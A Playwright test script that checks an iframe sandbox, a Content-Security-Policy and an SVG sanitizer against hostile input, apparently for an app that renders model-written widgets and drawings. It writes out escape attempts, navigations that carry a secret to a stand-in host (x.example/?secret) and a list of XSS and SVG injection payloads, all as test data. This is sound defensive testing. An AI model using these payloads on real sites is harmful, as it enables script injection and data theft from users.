// Escape test for the Tier 2 sandbox. Needs a real browser:
//   npx playwright install chromium && npm run test:sandbox
// or point it at any Chromium:  CHROMIUM_PATH=/path/to/chromium npm run test:sandbox
import { readFileSync } from "node:fs";
import { stripTypeScriptTypes } from "node:module";
import { chromium } from "playwright";
import { buildSrcDoc } from "../src/sandbox-doc.ts";

const attack = `<script>
  const r = {};
  try { parent.document.title; r.parentDom = "READ"; } catch { r.parentDom = "blocked"; }
  try { document.cookie = "a=1"; r.cookie = document.cookie ? "READ" : "blocked"; } catch { r.cookie = "blocked"; }
  try { localStorage.setItem("k", "v"); r.storage = "READ"; } catch { r.storage = "blocked"; }
  const cdn = document.createElement("script"); cdn.src = "https://cdn.jsdelivr.net/npm/d3@7"; let loaded = "blocked"; cdn.onload = () => loaded = "LOADED"; document.head.append(cdn);
  fetch("https://example.com").then(() => r.fetch = "SENT").catch(() => r.fetch = "blocked")
    .finally(() => { try { top.location = "https://example.com"; r.nav = "MOVED"; } catch { r.nav = "blocked"; }
                     setTimeout(() => { r.library = loaded; host.emit("result", r); }, 500); });
</script>`;

const browser = await chromium.launch(process.env.CHROMIUM_PATH
  ? { executablePath: process.env.CHROMIUM_PATH, args: ["--no-sandbox", "--disable-gpu"] } : {});
const page = await browser.newPage();
const HOME = "http://localhost:9/";   // a page without an address crashes Chrome when it frames the sandbox
let shown = "";
await page.route(HOME, (r) => r.fulfill({ contentType: "text/html", body: `<!doctype html>${shown}` }));
const show = (html) => { shown = html; return page.goto(HOME); };
await show(`<iframe id=f sandbox="allow-scripts"></iframe>
<script>window.got = new Promise(res => addEventListener("message", e => {
  if (e.source === document.getElementById("f").contentWindow && e.data.__widget) res(e.data.payload); }));</script>`);
await page.$eval("#f", (el, doc) => { el.srcdoc = doc; }, buildSrcDoc(attack));
const result = await page.evaluate(() => window.got);
console.log(result);
const leaked = Object.entries(result).filter(([, v]) => v !== "blocked");
if (leaked.length) { console.error("LEAK:", leaked); process.exit(1); }
console.log("sandbox held: every escape was blocked and host.emit worked");

// A frame may still send itself elsewhere, with what it knows in the address. The page's own policy stops that.
const policy = /http-equiv="Content-Security-Policy" content="([^"]+)"/.exec(readFileSync(new URL("../index.html", import.meta.url), "utf8"))[1];
const away = "https://x.example/?secret";
const leaving = [`<script>location.href = "${away}"</script>`, `<script>location.replace("${away}")</script>`, `<meta http-equiv="refresh" content="0;url=${away}">`, `<a id=a href="${away}">x</a><script>a.click()</script>`];
const asked = [];
await page.route((url) => url.href !== HOME, (r) => { asked.push(r.request().url()); return r.fulfill({ body: "out" }); });
async function leaves(html, head) {
  asked.length = 0;
  await show(`${head}<iframe id=f sandbox="allow-scripts"></iframe>`);
  await page.$eval("#f", (el, doc) => { el.srcdoc = doc; }, buildSrcDoc(html));
  await page.waitForTimeout(700);
  return asked.length > 0;
}
if (!await leaves(leaving[0], "")) { console.error("This test no longer sees a frame leave."); process.exit(1); }
for (const html of leaving) if (await leaves(html, `<meta http-equiv="Content-Security-Policy" content="${policy}">`)) { console.error("LEFT THE SANDBOX:", html); process.exit(1); }
await page.unrouteAll();
console.log(`page policy held: ${leaving.length} ways of leaving were blocked`);

// What a model writes into a drawing, once cleaned, holds nothing but drawing.
const box = '<rect width="9" height="9"/>';
const hostile = ["<script>alert(1)</script>", '<image href="https://x.example/a.png"/>', '<a href="javascript:alert(1)">', "<style>@import url(https://x.example/a.css)</style>", '<use href="https://x.example/a.svg#b"/>',
  '<foreignObject><img xmlns="http://www.w3.org/1999/xhtml" src="x" onerror="alert(1)"/></foreignObject>', '<set attributeName="href" to="javascript:alert(1)"/>', '<rect onload="alert(1)" fill="url(https://x.example/b)"/>',
  '<rect style="fill:url(https://x.example/c)"/>', '<rect style="fill:u\\72l(https://x.example/d)"/>', '<h:script xmlns:h="http://www.w3.org/1999/xhtml">alert(1)</h:script>', '<animate attributeName="fill" values="url(https://x.example/e);red"/>', "</svg><script>alert(1)</script><svg>", "<rect"];
await page.goto("about:blank");
const code = stripTypeScriptTypes(readFileSync(new URL("../src/components/picture.ts", import.meta.url), "utf8"));
const cleaned = await page.evaluate(async ({ code, hostile, box }) => {
  const { cleanPart } = await import(`data:text/javascript,${encodeURIComponent(code)}`);
  return { out: hostile.map((h) => cleanPart(h.startsWith("<a ") ? `${h}${box}</a>${box}` : h + box, 100, 100)?.moving ?? ""),
    kept: cleanPart('<defs><linearGradient id="g"><stop offset="0" stop-color="red"/></linearGradient></defs><rect fill="url(#g)" width="9" height="9"><animate attributeName="x" to="5" dur="1s"/></rect>', 100, 100) };
}, { code, hostile, box });
await browser.close();
const through = cleaned.out.map((o, i) => [hostile[i], o]).filter(([, o]) => /script|x\.example|on(load|error)|foreignObject|<a |<use|<set|<style|image /i.test(o));
if (through.length) { console.error("LEFT IN A DRAWING:", through); process.exit(1); }
if (!/url\(#g\)/.test(cleaned.kept.moving) || !/<animate /.test(cleaned.kept.moving) || /<animate /.test(cleaned.kept.still)) { console.error("A good drawing was damaged:", cleaned.kept); process.exit(1); }
console.log(`drawings held: ${hostile.length} hostile parts cleaned or refused`);
